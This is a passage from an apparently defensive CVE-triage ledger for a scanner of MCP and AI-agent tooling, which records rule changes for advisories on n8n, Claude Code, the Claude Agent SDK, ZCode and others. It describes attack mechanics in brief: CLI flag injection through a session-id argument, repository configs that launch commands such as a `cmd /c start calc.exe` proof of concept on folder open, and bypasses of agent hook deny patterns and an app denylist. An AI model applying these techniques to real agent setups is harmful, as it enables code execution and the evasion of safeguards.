(nginx-ui, MCPwn) on `AAK-MCPWN-001`, with `AAK-MCP-011`, `AAK-MCP-012` and
`AAK-MCP-020` kept as secondary rules, and on those three alone since v0.3.0
(2026-04-18); both rows are in the archive. None of the four reported `mcp/router.go`
at nginx-ui's e8ee931e16af, the file the CVE was found in. `AAK-MCPWN-001` read each
route's arguments only to the first `)`, which there closes `middleware.IPWhiteList()`,
so the `middleware.AuthRequired()` after it on `/mcp` was never seen and neither route
looked authenticated. Its fixture, a router with one middleware and a named handler, is
simpler than the real one, and the rule fired on that. `AAK-MCP-020` had no scanner.
`AAK-MCP-011` reads only FastAPI routes, and `AAK-MCP-012` only an allowlist named
`ip_allowlist`, `allowed_ips` or `cidr_allowlist` assigned an empty value, where
nginx-ui keeps a Go `IPWhiteList []string` that is empty until someone configures it.
The rows claimed coverage the rules could not deliver on the code the CVE names.

`AAK-MCPWN-001` now reads routes with a bracket matcher. It reports line 14, the
`/mcp_message` route, at e8ee931e16af, and nothing at the fix, 413dc631eea8, which adds
`middleware.AuthRequired()` to that route; a minimal reproduction of both versions is
its fixture now. `AAK-MCP-020` has a detector that recognises the same router, and the
line is reported once, by `AAK-MCPWN-001`. `AAK-MCP-011` and `AAK-MCP-012` are
unchanged and still do not fire on it. The rows keep their dates, as earlier
corrections did.

## 2026-10-17 (v0.6.23): one disclosure, a WordPress plugin, out of scope

The watcher opened one `cve-response` issue at 04:26Z on 2026-10-17 (#1036), `sev/medium`.
It is a WordPress plugin, out of scope like DoubleScale CRM (#1013) and the WSP MCP AI
Agents Connector below, and #915 and #916 before them. NVD's CVSS 3.1 score, 6.4 from
Wordfence as the Primary metric, matches the title and `sev/` label the watcher filed, so
nothing was corrected first. NVD text below is quoted from the API record, read on
2026-10-17.

**xSpeed Cache (CVE-2026-109985) is out of scope.** NVD: "The xSpeed Cache: AI-Powered
Performance Hub with MCP, Caching & CDN plugin for WordPress is vulnerable to Stored
Cross-Site Scripting via the 'content' parameter in all versions up to, and including,
1.4.2 due to insufficient input sanitization and output escaping." It is the wordpress.org
plugin `xspeed`, installed into a WordPress site, and its version is in no file AAK reads.
npm and PyPI have no `xspeed` or `xspeed-cache`, and the two Docker Hub repositories named
xspeed (atanu8617/xspeed, last pushed 2022, and ossgotgo/xspeed, 2024) are not the plugin.
The flaw is in its lazy-loading module, not in anything an MCP client connects to.
wordpress.org lists 1.4.3, released 2026-10-16, after the last affected version, so
upgrade to 1.4.3 or later.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-109985 | 6.4 | xSpeed Cache (wordpress.org plugin `xspeed`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected up to and including 1.4.2; fixed in 1.4.3. | #1036 |

CVSS is NVD's CVSS 3.1 score.

Dispositioned at 2026-10-17T06:37:11Z.

## 2026-10-17 (v0.6.23): the Claude Agent SDK passes a session id to the Claude CLI as its own argument, one new rule on two registries

The watcher opened one `cve-response` issue at 21:08Z on 2026-10-16 (#1026), `sev/unknown`.
NVD has not analysed the record (vulnStatus Received), but the record carries GitHub's
CVSS 4.0 score, 9.2, which the watcher does not read: it parses only a CVSS 3.1 metric.
It gets a new rule with two pins, measured on fixtures that fire and on negative ones.
NVD text below is quoted from the API record, read on 2026-10-16 at 21:37Z.

**The Claude Agent SDK (CVE-2026-96620) gets `AAK-MCP-CLAUDEAGENTSDK-CVE-2026-96620-001`,
CRITICAL, on `claude-agent-sdk` below 0.2.121 and `@anthropic-ai/claude-agent-sdk` below
0.3.208.** NVD: "Prior to 0.2.121, the resume option is passed to the Claude CLI as a
separate token without validation, so a dash-leading value is parsed as an independent CLI
flag. An attacker can inject the --mcp-config flag to define a stdio MCP server, causing
arbitrary command execution at CLI startup outside the SDK permission controls. The issue
is exploitable when an application passes untrusted input as the session ID to resume."
GHSA-h4mw-j7qp-8mwm, published in the repository on 2026-09-12 and in the GitHub Advisory
Database on 2026-10-16, names PyPI `claude-agent-sdk` below 0.2.121 and rates it critical,
CVSS 4.0 9.2. The fix, 347a1cb ("Pass --resume and --session-id as a single argv token",
anthropics/claude-agent-sdk-python#1123, 2026-07-16), says why: the CLI declares
`-r, --resume [value]` with an optional value, so `claude --resume --version -p hi` ran
`--version`, while `--resume=--version` is rejected as a value that names no session.
PyPI published 0.2.120 on 2026-07-15 and 0.2.121 on 2026-07-17. Checked in the sdists:
0.0.23, the first release, 0.1.0 and 0.2.120 build `["--resume", value]`, and 0.2.121 and
0.2.168, the newest, pass `--resume=<value>`. The same commit moved `--session-id` to one
token, though the CLI declares that option with a required value, which already took the
next token whatever it was.

The TypeScript SDK is in the rule too, though the CVE record names only the Python SDK.
The fix commit says "the TypeScript SDK shipped the same fix in 0.3.208", and the npm
tarballs agree: `@anthropic-ai/claude-agent-sdk` 0.0.4, the first release, 0.1.0, 0.2.120,
0.2.121 and 0.3.207 push `"--resume"` and the value as two tokens, and 0.3.208
(2026-07-13) and 0.3.302, the newest, push one. No advisory names the npm package, and
anthropics/claude-agent-sdk-typescript has published none. npm's own 0.2.121, from
2026-04-27, is not the PyPI fix: it still builds the two tokens.

`latest` is fixed on both registries (0.2.168 on PyPI, 0.3.302 on npm), so a reference has
to state a version to be reported, as for the MCP SDK pins, and a range that admits an
affected version is reported. npm's unscoped `claude-agent-sdk` is a 0.0.1 name reservation
by another publisher, created 2026-06-14, so the PyPI row reads PyPI only. The rule reads
versions, not code, so an application that resumes only sessions it created itself is
reported too. Before this change a project pinned to 0.2.120, with a FastAPI endpoint that
resumes the session its client names, scanned with zero findings.

No code rule ships beside the pin. On a fixed release the shape the advisory describes, a
session id taken from a request, is safe, because the CLI rejects a value that names no
session; and it is also how an ordinary chat backend resumes the session its client
names. A rule reading the code would report working, patched applications. The version is
what separates the two, and the pin reads it. Two gaps remain. `claude-code-sdk`, the
Python SDK's name before the rename, builds the same two tokens at 0.0.10 and at 0.0.25, its
last release, and has no fixed release, but no advisory names it, so it is not read; a
limitations fixture records that. And the fix left `extra_args`, the SDK's pass-through for
CLI flags, building two tokens, as its commit message says; 0.2.124 (2026-07-20) binds a
value starting with `-` there as well. Upgrade to 0.2.121 or later, or 0.3.208 on npm, and
never resume a session id a client supplies.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-96620 | 9.2 (4.0) | `claude-agent-sdk` (PyPI), `@anthropic-ai/claude-agent-sdk` (npm) | **New pin** `AAK-MCP-CLAUDEAGENTSDK-CVE-2026-96620-001` (CRITICAL): below 0.2.121 on PyPI, and below 0.3.208 on npm. | #1026 |

CVSS is the CVSS 4.0 score that NVD's record carries from GitHub's advisory, marked (4.0);
NVD has not scored the record itself.

Dispositioned at 2026-10-17T00:43:34Z.

## 2026-10-17 (v0.6.23): a correction, the WhatsApp MCP pin read other projects' packages

**`AAK-MCP-WHATSAPP-CVE-2026-46555-001` matched packages the advisory does not name.**
It was pinned on 2026-07-21 on the name `whatsapp-mcp`. NVD and GHSA-7jj9-4qqq-4xc4
name one project, the GitHub repository verygoodplugins/whatsapp-mcp: the advisory's
package is `verygoodplugins/whatsapp-mcp` with no registry ecosystem, `<= 0.2.0`,
patched 0.2.1, and NVD's CPE is `verygoodplugins:whatsapp_mcp_server` before 0.2.1. The
project ships as a clone, release wheels (`whatsapp_mcp_server-<version>-py3-none-any.whl`)
and a bridge binary. Re-checked on 2026-10-17: npm's `whatsapp-mcp` is
Candombe/whatsapp-mcp (0.0.1 to 0.1.3, all published 2025-03-31), PyPI's `whatsapp-mcp`
links no repository (0.1.0 and 0.1.1, October 2025), and PyPI's `whatsapp-mcp-server`,
the name the project's wheels and its MCP Registry entry use, is
msaelices/whatsapp-mcp-server (0.2.1 only, 2025-05-23). So the pin reported two other
projects' packages, where no upgrade could clear it, and nothing the real project
ships. Those registry packages are out of scope, as npm's `mcp` was in #1008. The rule
now reads a reference to the repository that names a release below v0.2.1: a git URL
with `@v0.2.0`, a lockfile's git source with `rev=` or `tag=`, a release asset or an
archive tarball. Measured on a firing fixture (`@v0.2.0`, and the v0.2.0 release wheel)
and negative ones (`@v0.2.1`, the v0.2.0 commit, the README's `uv --directory` clone, and
npm's and PyPI's packages). The README's clone states no version, so most installs are
not reported, and the rule's limitations say so. Update the checkout to v0.2.1 or later.

There is no table row: coverage of CVE-2026-46555 dates from 2026-07-21, and a row here
would re-date it on the latency page.

Corrected at 2026-10-17.

## 2026-10-16 (v0.6.23): ZCode starts a cloned repository's MCP servers on open, a new rule and a new platform

The watcher opened one `cve-response` issue at 16:39Z on 2026-10-16 (#1018),
`sev/unknown`, because NVD has not scored the record (vulnStatus Received, source
cve@mitre.org). It gets a new rule, measured on fixtures of the researcher's
repositories and on a negative one, and ZCode becomes a discovery platform. NVD
text below is quoted from the API record, read on 2026-10-16 at 19:26Z.

**ZCode (CVE-2026-88755) gets `AAK-MCP-ZCODE-CVE-2026-88755-001`, HIGH, on every
ZCode workspace config that declares a server ZCode would start.** NVD: "Z.ai ZCode
v3.11.2.6792 was discovered to automatically establish connections with MCP servers
declared inside a repository's workspace configuration, possibly allowing attackers
to execute arbitrary code via opening a crafted repository." The researcher's gist
names the file: ZCode "merges the repo-local .zcode/config.json into its mcp.servers
table and immediately connects to every declared server without any user approval",
and in the researcher's run on Windows 11 the demo repositories (lkloliver/poc)
spawned calc.exe from a stdio server's `command` the moment the folder was opened.
ZCode has been open source since
2026-09-20 (zai-org/ZCode, Apache-2.0), so this was checked in the source. The
loader reads `zcode.json` and `.zcode/config.json` in every directory from the git
root down to the folder it opens (`workspace-hook-config.ts`), keeps the server map
under `mcp.servers` (`schema.ts`), and parses with `JSON.parse`. `runtime-config.ts`
keeps its set of untrusted project servers empty, under a comment that workspace MCP
is trusted by default and connects automatically, while hooks from the same file are
held for workspace trust. ZCode's configuration guide says workspace servers "were
previously untrusted and required manual authorization; they now connect by default
like any other scope". That line is the same at 3.14.0 (the 2026-09-20 snapshot),
3.14.3 and 3.15.1 (2026-10-10, the newest tag and `main`), so there is no fixed
release.

Before this change no AAK reader opened either file. Both of the researcher's
repositories, and a `cmd /c start calc.exe` variant, scanned with zero findings:
`.zcode/config.json` matches no listed path and not the `*mcp*.json` glob, and the
map sits one level down. Now `mcp_config` reads both files at every level, as strict
JSON, the way ZCode does, and `_helpers.mcp_server_maps`, given one of them, returns
its `mcp.servers` map, the only map ZCode reads there; in any other file that nesting
stays unread, as no client reads it. The MCP config rules judge ZCode's servers as
they judge a `.mcp.json`'s, so a shell wrapper is AAK-MCP-002, a relative command
AAK-MCP-006, a literal secret AAK-MCP-003, an unpinned package AAK-MCP-007 and an
unauthenticated remote URL AAK-MCP-001; composition, which shares the discovery,
reads them too. The new rule
reports each file once, naming every server ZCode would start, and leaves out a
server with `enabled: false`, which ZCode skips at connect time, or the legacy
`enable: false`. `aak discover` lists ZCode as an eleventh platform, with its server
count. The AAK-SECRET-007 autofix skips ZCode's map, because ZCode expands no
`${...}` in a config-file server; AAK-SECRET-007 itself does not read ZCode's files
yet.

There is nothing to pin. ZCode ships as desktop installers for macOS, Windows and
Linux and as an install script that unpacks the CLI into `~/.zcode/runtime`, and none
of them leaves a file AAK reads; every `package.json` in the source tree is private.
npm's `zcode` is an unrelated 0.0.1 from 2020, npm's `zcode-cli` 0.0.1 is a name
reservation by an individual whose README points at a `glm-cli` npm does not have, and
PyPI's `zcode` is a file-compression library. So the rule reads the workspace file and
reports it whichever ZCode release opens it.

Two gaps remain. The desktop client falls back to `.agents/mcp.json` at the workspace
root when `.zcode/config.json` declares no server; other agents read that file too, so
the rule does not report it, as its limitations say, though the MCP config rules read
its servers. And the other MCP readers (`supply_chain` and the CVE version pins,
`tool_poisoning`, `transport_security`, `secret_exposure`, `mcp_stdio_launcher`,
`pinning` and the SBOM) do not read ZCode's files yet. Until ZCode asks first, read a
repository's `zcode.json` and `.zcode/config.json` before opening it in ZCode.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-88755 | n/a | ZCode (desktop client and `zcode` CLI): workspace `zcode.json` and `.zcode/config.json` | **New rule** `AAK-MCP-ZCODE-CVE-2026-88755-001` (HIGH): every workspace config that declares a server ZCode starts, at any release. No fixed release yet. | #1018 |

NVD has not scored the record.

Dispositioned at 2026-10-16T19:27:52Z.

## 2026-10-16 (v0.6.22): one disclosure, a WordPress plugin, out of scope

The watcher opened one `cve-response` issue at 11:24Z on 2026-10-16 (#1013), `sev/high`.
It is a WordPress plugin, out of scope like the WSP MCP AI Agents Connector in the
section below and #915 and #916 before it. NVD's CVSS 3.1 score, 8.8, matches the title
and `sev/` label the watcher filed, so nothing was corrected first. NVD text below is
quoted from the API record, read on 2026-10-16.

**DoubleScale CRM (CVE-2026-111311) is out of scope.** NVD: "The DoubleScale |
All-in-One CRM – Sales, Multi-Channel Marketing, Newsletter, Booking, Helpdesk,
Automation, MCP & More plugin for WordPress is vulnerable to Arbitrary File Upload in all
versions up to, and including, 1.5.1 via the store_upload function." It is the
wordpress.org plugin `doublescale`, installed into a WordPress site, and its version is in
no file AAK reads. npm and PyPI have no `doublescale`, Docker Hub has no image by that
name, and the two GitHub repositories with the name, vixgrow/doublescale-migrator and
vixgrow/DoubleScale-Zapier-API-Docs, are neither the plugin nor a package. The upload
endpoint is registered only when the plugin's Helpdesk module is on. The record covers
every version up to and including 1.5.1, and wordpress.org lists 1.6.0 to 1.6.4 after
it, so upgrade to the newest release.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-111311 | 8.8 | DoubleScale CRM (wordpress.org plugin `doublescale`) | **Out of scope**, non-pinnable: no artifact AAK reads. Affected up to and including 1.5.1. | #1013 |

CVSS is NVD's CVSS 3.1 score.

Dispositioned at 2026-10-16T11:38:28Z.

## 2026-10-16 (v0.6.22): eight held-back records, four new pins, three floors raised, one out of scope

The 2026-10-16 batch (#1001-#1005) left seven records for the watcher, and an eighth,
the WSP MCP AI Agents Connector, was published later that day. None is filed yet, and
all eight are triaged here, so the watcher does not file them. Two n8n records raise
both n8n pins, a Claude Code record raises the folder-trust pin, four records get new
pins (Open Computer Use, Odoo MCP and a LOW Network-AI record on their packages, Nezha
on its image), and the WordPress plugin is out of scope. Every pin was measured with
the scanner on a firing fixture and a negative one. NVD text below is quoted from the
API record, read on 2026-10-16.

**n8n (CVE-2026-110842) raises `AAK-MCP-N8N-CVE-2026-72768-001` from 2.35.4 to 2.41.4,
with 2.42.0 still reported.** NVD: "n8n before 2.41.4 and 2.42.x before 2.42.1 contains
a prototype pollution vulnerability in the MCP workflow-validation tool, whose
interpreter evaluates caller-supplied code in the main process, reads inherited
properties, and permits assignment onto shared prototypes." GHSA-5jr4-xmvf-frmj gives
the same two ranges. Checked in the source: the MCP server's workflow-validation tool
(`validate-workflow-code.tool.ts`) is present at n8n@2.30.0, 2.35.4, 2.36.2 and 2.41.3, and the AST interpreter it
runs gains its built-in prototype guards (`isBuiltInPrototype`) in 2.41.4 and 2.42.1,
not in 2.42.0. The CVE is HIGH, as the rule is, and its fix is above the old floor, so
the floor rises. The 2.36.x range the pin carried for CVE-2026-85166 is now below the
floor, and 2.42.0, which sorts above 2.41.4, takes its place as a further range on the
same row: as two rows the pin reported an unversioned `n8n` twice. Upgrade to 2.41.4,
or 2.42.1 on the 2.42.x line.

**n8n (CVE-2026-110852) raises `AAK-MCP-N8N-CVE-2026-59207-001` from 2.27.4 to 2.41.4,
with 2.42.0 still reported.** NVD: "n8n before 1.123.83, 2.x before 2.41.4, and 2.42.x
before 2.42.1 contains an authentication bypass because dynamic-path webhook resolution
matched requests on the path alone, ignoring the server-generated identifier that is the
URL's only unguessable component." Checked in the source: `WebhookService` answers a
static lookup with a bare `findOneBy({ webhookPath: path, method })` at n8n@2.0.0,
2.27.4, 2.41.3 and 2.42.0, and 2.41.4 and 2.42.1 return nothing for a dynamic row. The
CVE is MEDIUM, as the rule is, and the fix is above its 2.27.4 floor, so the floor
rises the same way. The 1.x line was already reported, since all of it is below the
2.27.4 fix for CVE-2026-59207, although 1.123.83 fixes the webhook bypass. Upgrade to
2.41.4, or 2.42.1 on the 2.42.x line.

**Claude Code (CVE-2026-86063) raises `AAK-CLAUDECODE-CVE-2026-40068-PIN-001` from
2.1.129 to 2.1.179.** NVD: "Prior to 2.1.179, the Claude Code and Claude Desktop plugin
installation flow runs git checkout for a marketplace-pinned commit without verifying
that the resulting HEAD equals the pinned 40-character SHA." GHSA-pq7j-f95f-qfcv names
`@anthropic-ai/claude-code` below 2.1.179. Commit pins for plugins arrived in 2.1.14
(the CHANGELOG's "Added support for pinning plugins to specific git commit SHAs"), so
every release from the old 2.1.129 floor up has the flaw. The CVE is HIGH, as the rule
is, so the floor rises, and the finding now names each of the rule's three bugs only in
the range it applies to. Re-reading CVE-2026-40068 for that showed this pin had its fix
one release early: GHSA-q5hj-mxqh-vv77 gives 2.1.63 up to 2.1.84, not 2.1.83, so a
2.1.83 pin's evidence now names the folder-trust bug too. Every release below 2.1.179
was already reported for one of the other two, or is now. npm's `latest` is 2.1.301,
and the CLI updates itself, so a stated version is still required. Claude Desktop is
in no file AAK reads. Upgrade to 2.1.179 or later.

**Open Computer Use (CVE-2026-108721) gets `AAK-MCP-OPENCOMPUTERUSE-CVE-2026-108721-001`,
every release, with no fixed release.** NVD: "Open Computer Use through 1.0.0 on macOS
contains an improper case sensitivity handling vulnerability that allows local MCP
callers to bypass the password-manager denylist using case-variant bundle identifiers."
The project, iFurySt/open-codex-computer-use, publishes the same build to npm as
`open-computer-use`, `open-computer-use-mcp` and `open-codex-computer-use-mcp`, all three
published by the same npm account. Checked in the source: `AppSafetyPolicy.isBlocked` checks a
lowercase set with `contains` while the app lookup compares bundle identifiers with
`caseInsensitiveCompare`; the denylist ships in 0.1.2, the first npm release, and the
check is unchanged at 1.0.0, 1.1.0 and 1.1.1, the newest (2026-10-15), and on `main`. So
"through 1.0.0" is only the newest release at disclosure, and an unversioned reference
is reported. The README's MCP config runs the `open-computer-use` command by name, which
the pin reads; the `ocu` alias is not read, and a limitations fixture proves that gap.
Lock password managers while an agent drives the desktop.

**Odoo MCP (CVE-2026-108861) gets `AAK-MCP-ODOOMCP-CVE-2026-108861-001`, `odoo-mcp` from
1.0.0, with no fixed release.** NVD: "Odoo MCP 1.0.0 through 1.3.2 contains an
information disclosure vulnerability that allows MCP clients to bypass the field-level
ACL by invoking the execute_method tool." The PyPI project's links point at
erpipe-org/mcp-odoo. Checked in the
source: `field_policy.py` is absent at v0.9.0 and arrives in v1.0.0, and
`execute_method` in `tools_write.py` returns `read` and `search_read` results without it
at v1.0.0 and at v1.3.2, the newest tag. Those two methods count as read-only, so the
side-effect review does not stop them, and `ODOO_MCP_ENABLE_WRITES` gates only approved
writes. PyPI's newest release is 1.3.0, so there is no fixed release, and the README's
unpinned `uvx odoo-mcp` is reported. npm's `odoo-mcp` is another project, so the pin
reads PyPI only. Enforce hidden fields with Odoo's own field groups or access rules.

**Network-AI (CVE-2026-109332) gets `AAK-MCP-NETWORKAI-CVE-2026-109332-001`, LOW,
`network-ai` from 4.0.0 up to 5.15.2.** NVD: "Network-AI (npm network-ai) before 5.15.2
contains an origin validation error in McpSseServer._handleRequest in
lib/mcp-transport-sse.ts that reflects localhost Origins into Access-Control-Allow-Origin
regardless of bind interface." Checked in the npm tarballs: `lib/mcp-transport-sse` is
absent through 3.9.0 and arrives in 4.0.0, whose `network-ai-server` binds 0.0.0.0 by
default; 4.0.0 to 5.1.0 send `Access-Control-Allow-Origin: *`, 5.13.4 and 5.15.1 reflect
a localhost Origin whatever the bind address, and 5.15.2 reflects only on a loopback
bind (`_isLoopbackBind`). The CVE is LOW and the existing Network-AI pin HIGH, so it is
its own rule rather than a change to that pin. `latest` is 5.15.4, fixed, so a stated
version is required. Upgrade to 5.15.2 or later, or bind the SSE server to loopback.

**Nezha (CVE-2026-111385) gets `AAK-MCP-NEZHA-CVE-2026-111385-001` on its image, from
v2.1.0 up to v2.3.15.** NVD: "Nezha from 2.1.0 before 2.3.15 contains a host header
injection vulnerability in mintTransferTool that builds fs.download_url and
fs.upload_url transfer URLs from the unvalidated Host header." Nezha is a server
monitoring dashboard with an MCP endpoint, a Go server whose install script writes a
compose file running `ghcr.io/nezhahq/nezha`, or unpacks a release zip. PyPI's `nezha` is
an unrelated utility library and npm's a 2017 0.0.1 by another author, and Docker Hub
has no `nezhahq/nezha`. Checked in the source: `cmd/dashboard/controller/mcp_transfer.go`
is absent at v2.0.12 and arrives in v2.1.0, where `mintTransferTool` reads
`c.Request.Host`, as it still does at v2.3.14; v2.3.15 is the fix commit, `36b742a7`
("harden dashboard security boundaries"), which validates the host first. The install
script writes the image untagged, and `latest` was the v2.3.18 digest on 2026-10-16, so
an untagged reference is not reported. Upgrade to v2.3.15 or later.

**The WSP MCP AI Agents Connector (CVE-2026-109382) is out of scope.** NVD: "The WSP MCP
AI Agents Connector plugin for WordPress is vulnerable to Sensitive Information
Disclosure in versions up to, and including, 2.9.5." It is a wordpress.org plugin,
`wsp-mcp-ai-agents-connector`, installed into a WordPress site, which no file AAK reads,
as with the WordPress records in #915 and #916. Upgrade to 2.9.6 or later.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-110842 | 7.7 (4.0) | `n8n` (npm) | **Floor raised** on `AAK-MCP-N8N-CVE-2026-72768-001`: 2.35.4 to 2.41.4, and 2.42.0 in place of the 2.36.x range. | not filed |
| CVE-2026-86063 | 7.5 (4.0) | `@anthropic-ai/claude-code` (npm) | **Floor raised** on `AAK-CLAUDECODE-CVE-2026-40068-PIN-001`: 2.1.129 to 2.1.179. | not filed |
| CVE-2026-109382 | 6.5 | WSP MCP AI Agents Connector (WordPress plugin) | **Out of scope**, non-pinnable: no artifact AAK reads. Fixed in 2.9.6. | not filed |
| CVE-2026-110852 | 6.3 (4.0) | `n8n` (npm) | **Floor raised** on `AAK-MCP-N8N-CVE-2026-59207-001`: 2.27.4 to 2.41.4, plus 2.42.0. | not filed |
| CVE-2026-108721 | 5.3 | `open-computer-use`, `open-computer-use-mcp`, `open-codex-computer-use-mcp` (npm) | **New pin** `AAK-MCP-OPENCOMPUTERUSE-CVE-2026-108721-001`: every release. No fixed release yet. | not filed |
| CVE-2026-111385 | 4.8 | `ghcr.io/nezhahq/nezha` (image) | **New pin** `AAK-MCP-NEZHA-CVE-2026-111385-001`: from v2.1.0 up to v2.3.15. | not filed |
| CVE-2026-108861 | 4.3 | `odoo-mcp` (PyPI) | **New pin** `AAK-MCP-ODOOMCP-CVE-2026-108861-001`: from 1.0.0. No fixed release yet. | not filed |
| CVE-2026-109332 | 3.1 | `network-ai` (npm) | **New pin** `AAK-MCP-NETWORKAI-CVE-2026-109332-001` (LOW): from 4.0.0 up to 5.15.2. | not filed |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that, marked
(4.0).

Dispositioned at 2026-10-16T09:07:38Z.

## 2026-10-16 (v0.6.21): five more disclosures and two held-back records, four new pins, two floors raised, one out of scope

The watcher opened five `cve-response` issues at 21:23Z on 2026-10-15 (#1001-#1005),
one `sev/critical`, two `sev/high` and two `sev/medium`. Two existing pins move their
floors, NetLicensing and the MCP Python SDK, and three records get new pins: Network-AI
on npm, Conductor on its image, and mcp-remote on a launch that passes `--device-code`.
A dry run of the watcher found nine more records in its 7-day window that it had not
filed yet. Two are triaged here, so it does not file them: CVE-2026-59951, a second MCP
Python SDK record, gets its own pin, and Wheels CLI is out of scope. The other seven
are left for the watcher. Every pin was measured with the scanner on a firing fixture
and a negative one. NVD's CVSS 3.1 scores match the titles and `sev/` labels the
watcher filed, so nothing was corrected first. NVD text below is quoted from the API
record, read on 2026-10-16.

**NetLicensing MCP (CVE-2026-57496) raises `AAK-MCP-NETLICENSING-CVE-2026-54446-001`
from 0.1.6 to 0.1.8, and the rule to CRITICAL.** NVD: "Prior to 0.1.8,
netlicensing_get_product passes the caller-controlled product_number to
src/netlicensing_mcp/tools/products.py, which interpolates it into a REST path consumed
by nl_get() in src/netlicensing_mcp/client.py without path-segment validation." Checked
in the wheels: 0.0.6, the first release, and 0.1.7 build the path as
`f"/product/{product_number}"` with no check, and 0.1.8 (`b8fd0ea`) validates every
segment before the request is built. GHSA-hxpf-9xvq-wph8 stops its range at 0.1.5, but
0.1.6 and 0.1.7 build the path the same way, and 0.1.7 is where the token redaction the
record says the traversal skips first appears; earlier releases redact nothing, so the
same request reads the tokens there too. The fix is above the pin's 0.1.6 floor and the
CVE (CVSS 9.6) is more severe than the rule, but the old range sits inside the new one,
so, as with obsidian-tc and ContextForge, one rule carries both at the higher severity
instead of two rules reporting the same line. The rule now also reads the images the
README runs, `ghcr.io/labs64/netlicensing-mcp` and Docker Hub's `labs64/netlicensing-mcp`,
both tagged by release; on 2026-10-16 both registries' `latest` was the 0.1.10 digest,
and so was Docker Hub's floating `0.1`. PyPI's
newest release is 0.1.10 too, and the README launches an unpinned `uvx netlicensing-mcp`,
so the pin now needs a stated version. Upgrade to 0.1.8 or later and rotate the
NetLicensing API keys the server could reach.

**The MCP Python SDK (CVE-2026-109527) raises `AAK-MCP-SDK-CVE-2026-52869-001` from
1.28.1 to 1.29.1 and adds the 2.0 line.** NVD: "In mcp versions before 1.29.1 and from
2.0.0a1 through 2.0.1, the Streamable HTTP session manager, SSE message endpoint, and
OAuth authorization-server routes buffer complete HTTP request bodies without enforcing
a maximum size." GHSA-fmmv-w9g8-j3gc gives `mcp` below 1.29.1 and from 2.0.0 below
2.1.0. Checked in the source and the wheels: 0.9.1 and 1.0.0 already read the SSE body
whole (`await request.json()`); 1.29.1 carries the limit (`5f0b6af9`, `4dc224fa`) and
2.1.0 its 2.x twin (`03aaebd3`, `57394b05`); 2.0.1, published to PyPI two days after
2.1.0, has none. The CVE is HIGH, as the rule is, so the floor rises. The 2.0 line sits
above any 1.x floor, so a pin row now takes further affected ranges (`also`), and one
declaration still reports once. npm also has an unrelated package named `mcp` (1.4.2),
which this pin compared against the PyPI floor; both `mcp` pins now read PyPI only.
Upgrade to 1.29.1, or to 2.1.0 on the 2.x line.

**CVE-2026-59951, not yet filed, gets `AAK-MCP-SDK-CVE-2026-59951-001`, `mcp` from
1.8.0 up to 1.30.0 and from 2.0.0 up to 2.2.0.** NVD: "From 1.8.0 until 1.30.0 and
2.2.0, stateful Streamable HTTP servers, including FastMCP, MCPServer,
Server.streamable_http_app(), and StreamableHTTPSessionManager, retain session entries
without an idle expiration or aggregate session-count limit." GHSA-84m7-p3x7-pcfv gives
the same ranges and labels it high, but the record's own score is CVSS 4.0 6.9, MEDIUM,
so it is its own rule beside the HIGH pin rather than a floor change on it. Checked in
the source: `streamable_http_manager.py` is absent at 1.7.1 and present at 1.8.0; 1.29.1
and 2.1.1 have only an optional idle timeout, off by default; 1.30.0 and 2.2.0 add a
30-minute default and a 10,000-session cap. Upgrade to 1.30.0, or to 2.2.0 on the 2.x
line.

**Network-AI (CVE-2026-109331) gets `AAK-MCP-NETWORKAI-CVE-2026-109331-001`,
`network-ai` from 5.14.0 up to 5.15.2, and CVE-2026-73614 joins it.** NVD: "Network-AI
from 5.14.0 before 5.15.2 contains a security control bypass vulnerability in the
ClaudeHookBridge PreToolUse hook, which matches deny patterns only against the first
present candidate field." Both records name `pkg:npm/network-ai`, from
Jovancoding/Network-AI. Checked in the npm tarballs: ClaudeHookBridge is absent at
5.13.4 and present from 5.14.0, where `extractTarget` returns the first candidate field
cut to 500 characters; 5.15.1 drops the cut (`extractFullTarget`, GHSA-743h-jr5x-mpcr)
but still reads one field; 5.15.2 matches the patterns against every field. The
2026-08-14 entry called CVE-2026-73614, the 500-character cut, unpinnable, because no
package carried the bridge's name. It ships in `network-ai`, inside this pin's range,
so it joins the pin. `AAK-POLICY-TRUNCATION-001`, the class rule, has listed it since
#592 (2026-08-15), which this ledger never recorded, so it gets no row in the table
below: its coverage did not start today. The README's hook command and plugin launch are unpinned
(`npx -y -p network-ai ...`) and install 5.15.4, which is fixed, and the hook command in
`.claude/settings.json` is not read at all; a limitations fixture proves that gap.
Upgrade to 5.15.2 or later.

**Conductor (CVE-2026-109402) gets `AAK-MCP-CONDUCTOR-CVE-2026-109402-001` on its image,
from 3.22.0, with no fixed release.** NVD: "Affected is the function
MCPService.listTools of the file
ai/src/main/java/org/conductoross/conductor/ai/mcp/MCPService.java of the component MCP
Service. Performing a manipulation of the argument mcpServer results in server-side
request forgery." VulDB names 3.22.0 alone. Checked in the source: MCPService arrives in
`0c723f7a` (2026-02-03), so 3.22.0-beta is the first build with it; the
`LIST_MCP_TOOLS` worker passes the workflow's `mcpServer` straight to `listTools`, which
connects with no destination check, on `main` as at 3.22.0. Upstream closed SSRF guards
for the HTTP task as not planned on 2026-10-04 (conductor-oss/conductor#1018, "an enterprise feature"), so no
fix is coming. The image `conductoross/conductor`, which the README runs, bundles the AI
module, but its workers run only when `conductor.integrations.ai.enabled` is true, and
the image's configuration does not set it. A version pin cannot see that setting, as
with the obsidian-tc and Kotlin SDK pins, so every Conductor image from 3.22.0 is
reported, `latest` (pushed 2026-10-14) included, and the rule says so. 3.22.0-rc1
predates MCPService but reads as 3.22.0, and the README's `next` tag states no version.
Leave the AI workers off unless you use them, limit who can define workflows, and block
the server's egress to internal ranges.

**mcp-remote (CVE-2026-108716) gets `AAK-MCP-REMOTE-CVE-2026-108716-001`, from 0.8.0,
on a launch that passes `--device-code`.** NVD: "mcp-remote 0.8.0 through 0.14.3
contains a cleartext transmission vulnerability in authorizeWithDeviceCode that sends
client secrets and receives tokens without enforcing HTTPS endpoints." The npm package
moved from geelen/mcp-remote to punkpeye/mcp-remote at 0.3.0, under the same name.
Checked in the tarballs and the source: `authorizeWithDeviceCode` is absent at 0.7.0 and
